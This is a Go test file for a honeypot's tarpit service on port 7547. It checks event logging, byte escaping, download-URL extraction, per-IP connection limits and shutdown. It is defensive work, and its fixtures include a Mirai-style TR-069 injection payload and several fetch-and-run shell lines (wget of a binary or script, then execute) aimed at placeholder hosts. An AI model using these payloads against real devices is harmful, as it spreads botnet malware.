package services

import (
	"bytes"
	"context"
	"errors"
	"io"
	"net"
	"os"
	"strconv"
	"strings"
	"testing"
	"time"

	"honeypot-agent/internal/models"
	"honeypot-agent/internal/shipper"
)

// startTarpit runs RunTarpit (story port 7547) on a free local port, like startHTTP. stop ends it and
// waits until every session has ended, so by then all the events are written.
func startTarpit(t *testing.T, s *shipper.Shipper) (addr string, stop func()) {
	t.Helper()
	free, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	addr = free.Addr().String()
	free.Close()

	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	result := make(chan error, 1)
	go func() { result <- RunTarpit(ctx, addr, "tarpit-test", 7547, s) }()

	stop = func() {
		t.Helper()
		cancel()
		select {
		case err := <-result:
			if err != nil {
				t.Errorf("on shutdown RunTarpit should return nil, it returned %v", err)
			}
		case <-time.After(shutdownWait + time.Second):
			t.Fatal("RunTarpit did not stop")
		}
	}
	return addr, stop
}

// dialTarpit connects to the tarpit, retrying while it isn't listening yet. (A test connection just to
// see whether it listens would be a knock too: an event, and a slot taken for minSlotTime.)
func dialTarpit(t *testing.T, addr string) net.Conn {
	t.Helper()
	for start := time.Now(); ; time.Sleep(20 * time.Millisecond) {
		c, err := net.Dial("tcp", addr)
		if err == nil {
			t.Cleanup(func() { c.Close() })
			return c
		}
		if time.Since(start) > 2*time.Second {
			t.Fatalf("the tarpit is not listening: %v", err)
		}
	}
}

// closedWithin reports whether the server closed c within d (EOF or reset), rather than staying quiet.
func closedWithin(c net.Conn, d time.Duration) bool {
	c.SetReadDeadline(time.Now().Add(d))
	_, err := io.Copy(io.Discard, c) // nil = EOF
	return !errors.Is(err, os.ErrDeadlineExceeded)
}

// setTarpitListenTime shortens tarpitListenTime for one test; the result puts it back.
func setTarpitListenTime(d time.Duration) (restore func()) {
	old := tarpitListenTime
	tarpitListenTime = d
	return func() { tarpitListenTime = old }
}

// checkPortScan checks the fields every tarpit event has.
func checkPortScan(t *testing.T, e models.HoneypotEvent, clientPort int) {
	t.Helper()
	if e.EventType != "port_scan" || e.Protocol != "TCP_RAW" || e.TargetPort != 7547 || e.NodeID != "tarpit-test" {
		t.Errorf("event %s/%s, port %d, node %q (expected port_scan/TCP_RAW, 7547, tarpit-test)",
			e.EventType, e.Protocol, e.TargetPort, e.NodeID)
	}
	if e.SourceIP != "127.0.0.1" || (clientPort != 0 && e.SourcePort != clientPort) || e.SourcePort == 0 {
		t.Errorf("source %s:%d (expected 127.0.0.1:%d)", e.SourceIP, e.SourcePort, clientPort)
	}
	if len(e.SessionID) != 16 {
		t.Errorf("session_id %q (expected 16 hex characters)", e.SessionID)
	}
}

// localPort is the client's port of c, the one the server sees as source_port.
func localPort(t *testing.T, c net.Conn) int {
	t.Helper()
	_, text, _ := net.SplitHostPort(c.LocalAddr().String())
	port, err := strconv.Atoi(text)
	if err != nil {
		t.Fatal(err)
	}
	return port
}

// An exploit like the one Mirai variants send to TR-069 (7547): logged as one port_scan, with the
// bytes escaped and the download URL found in them.
func TestTarpitLogsFirstBytes(t *testing.T) {
	defer setTarpitListenTime(300 * time.Millisecond)()
	var out bytes.Buffer
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""))

	payload := "POST /UD/act?1 HTTP/1.1\r\nHost: 127.0.0.1:7547\r\n\r\n" +
		"<NewNTPServer1>cd /tmp;wget http://203.0.113.7/bins/mips\n./mips</NewNTPServer1>\x00\xff\t\\"
	c := dialTarpit(t, addr)
	c.Write([]byte(payload))
	if !closedWithin(c, 2*time.Second) {
		t.Fatal("the connection is still open after tarpitListenTime")
	}
	stop()

	events := parseEvents(t, out.String())
	if len(events) != 1 {
		t.Fatalf("%d events (expected 1 port_scan): %+v", len(events), events)
	}
	checkPortScan(t, events[0], localPort(t, c))
	want := &models.PayloadDetails{
		RawData: `POST /UD/act?1 HTTP/1.1\r\nHost: 127.0.0.1:7547\r\n\r\n` +
			`<NewNTPServer1>cd /tmp;wget http://203.0.113.7/bins/mips\n./mips</NewNTPServer1>\x00\xff\t\\`,
		ExtractedURL: "http://203.0.113.7/bins/mips",
	}
	if got := events[0].PayloadDetails; got == nil || *got != *want {
		t.Errorf("payload_details:\n got  %+v\n want %+v", got, want)
	}
}

// Mirai waits for the server to speak first: a client that sends nothing is logged after
// tarpitListenTime, without payload_details, with the time it connected. One that leaves at once too.
func TestTarpitSilentClients(t *testing.T) {
	const listen = 400 * time.Millisecond
	defer setTarpitListenTime(listen)()
	var out bytes.Buffer
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""))

	dialing := time.Now()
	silent := dialTarpit(t, addr)
	connected := time.Now()
	if closedWithin(silent, listen/2) {
		t.Fatal("closed before tarpitListenTime: the client had no time to send anything")
	}
	if !closedWithin(silent, 2*time.Second) {
		t.Fatal("still open long after tarpitListenTime")
	}

	leaving := dialTarpit(t, addr)
	leaving.Close()
	stop()

	events := parseEvents(t, out.String())
	if len(events) != 2 {
		t.Fatalf("%d events (expected 2 port_scan): %+v", len(events), events)
	}
	for _, e := range events {
		checkPortScan(t, e, 0)
		if e.PayloadDetails != nil {
			t.Errorf("payload_details %+v (expected none: nothing was sent)", e.PayloadDetails)
		}
	}
	if events[0].SourcePort != localPort(t, silent) {
		t.Fatalf("the first event is not the silent client's: %+v", events)
	}
	stamp, err := time.Parse(time.RFC3339, events[0].Timestamp)
	if err != nil {
		t.Fatal(err)
	}
	// between the dial and well before the end of the wait (the timestamp is cut to whole milliseconds)
	if stamp.Before(dialing.Truncate(time.Millisecond)) || stamp.After(connected.Add(listen/2)) {
		t.Errorf("timestamp %s, connected at %s: it should be the time of the knock, not of the end of the wait",
			stamp.Format(time.RFC3339Nano), connected.UTC().Format(time.RFC3339Nano))
	}
}

// Only the first tarpitFirstBytes go into raw_data, and once they are in, there is nothing left to wait for.
func TestTarpitFirstBytesLimit(t *testing.T) {
	defer setTarpitListenTime(3 * time.Second)()
	var out bytes.Buffer
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""))

	c := dialTarpit(t, addr)
	c.Write(bytes.Repeat([]byte("A"), 3000))
	if !closedWithin(c, time.Second) {
		t.Error("tarpitFirstBytes have arrived, but it still waits for tarpitListenTime")
	}
	stop()

	events := parseEvents(t, out.String())
	if len(events) != 1 || events[0].PayloadDetails == nil {
		t.Fatalf("expected 1 port_scan with payload_details: %+v", events)
	}
	if raw := events[0].PayloadDetails.RawData; raw != strings.Repeat("A", tarpitFirstBytes) {
		t.Errorf("raw_data has %d bytes (expected the first %d)", len(raw), tarpitFirstBytes)
	}
}

// One IP holds at most tarpitMaxPerIP tarpit connections (its own limit, not the services' 10); the
// extra one is closed without an event. On shutdown the open ones are closed at once and still logged.
func TestTarpitLimitAndShutdown(t *testing.T) {
	defer setTarpitListenTime(time.Minute)()
	var out bytes.Buffer
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""))

	for i := 0; i < tarpitMaxPerIP; i++ {
		c := dialTarpit(t, addr)
		if closedWithin(c, 200*time.Millisecond) {
			t.Fatalf("connection %d of %d was refused", i+1, tarpitMaxPerIP)
		}
	}
	extra := dialTarpit(t, addr)
	if !closedWithin(extra, time.Second) {
		t.Fatalf("connection %d from one IP was accepted (the limit is %d)", tarpitMaxPerIP+1, tarpitMaxPerIP)
	}

	start := time.Now()
	stop()
	if d := time.Since(start); d > time.Second {
		t.Errorf("shutdown took %v (the open connections should be closed right away)", d)
	}
	events := parseEvents(t, out.String())
	if len(events) != tarpitMaxPerIP {
		t.Fatalf("%d events (expected %d: one per accepted connection, none for the refused one)",
			len(events), tarpitMaxPerIP)
	}
	for _, e := range events {
		checkPortScan(t, e, 0)
	}
}

func TestTarpitPayload(t *testing.T) {
	tests := []struct {
		first   string
		raw     string
		url     string
		nothing bool
	}{
		{first: "", nothing: true},
		{first: "\x16\x03\x01\x02\x00\x01", raw: `\x16\x03\x01\x02\x00\x01`}, // a TLS ClientHello
		{first: "GET / HTTP/1.0\r\n\r\n", raw: `GET / HTTP/1.0\r\n\r\n`},
		// \r\n ends the URL: it is searched before escaping
		{first: "wget http://203.0.113.9/a.sh\r\nsh a.sh", raw: `wget http://203.0.113.9/a.sh\r\nsh a.sh`,
			url: "http://203.0.113.9/a.sh"},
		// like in the shell: wget without a scheme fetches over http
		{first: "cd /tmp; wget 203.0.113.9/b", raw: `cd /tmp; wget 203.0.113.9/b`, url: "http://203.0.113.9/b"},
		// a terminal escape sequence inside the URL comes out escaped, like raw_data
		{first: "tftp://203.0.113.9/\x1b[2Jx", raw: `tftp://203.0.113.9/\x1b[2Jx`, url: `tftp://203.0.113.9/\x1b[2Jx`},
	}
	for _, tt := range tests {
		got := tarpitPayload([]byte(tt.first))
		if tt.nothing {
			if got != nil {
				t.Errorf("%q: %+v (expected nil)", tt.first, got)
			}
			continue
		}
		if got == nil || got.RawData != tt.raw || got.ExtractedURL != tt.url {
			t.Errorf("%q:\n got  %+v\n want raw %q, url %q", tt.first, got, tt.raw, tt.url)
		}
	}
}

func TestEscapeBytes(t *testing.T) {
	tests := []struct{ in, want string }{
		{"", ""},
		{"GET / HTTP/1.0", "GET / HTTP/1.0"},
		{" ~", " ~"},                             // the first and last printable bytes
		{"\x1f\x7f", `\x1f\x7f`},                 // just outside them
		{"\r\n\t", `\r\n\t`},                     // the usual control characters, readable
		{`a\b`, `a\\b`},                          // so "\x41" sent as text can't pass for the byte 0x41
		{"\x00\x1b\x80\xff", `\x00\x1b\x80\xff`}, // NUL, ESC, high bytes
		{"ț", `\xc8\x9b`},                        // UTF-8 too: the bytes exactly as sent
		{`"'<>&;|$()`, `"'<>&;|$()`},             // JSON and the dashboard escape these
		{"\x16\x03\x01\x00\xa5\x01", `\x16\x03\x01\x00\xa5\x01`}, // TLS
	}
	for _, tt := range tests {
		if got := escapeBytes([]byte(tt.in)); got != tt.want {
			t.Errorf("escapeBytes(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}
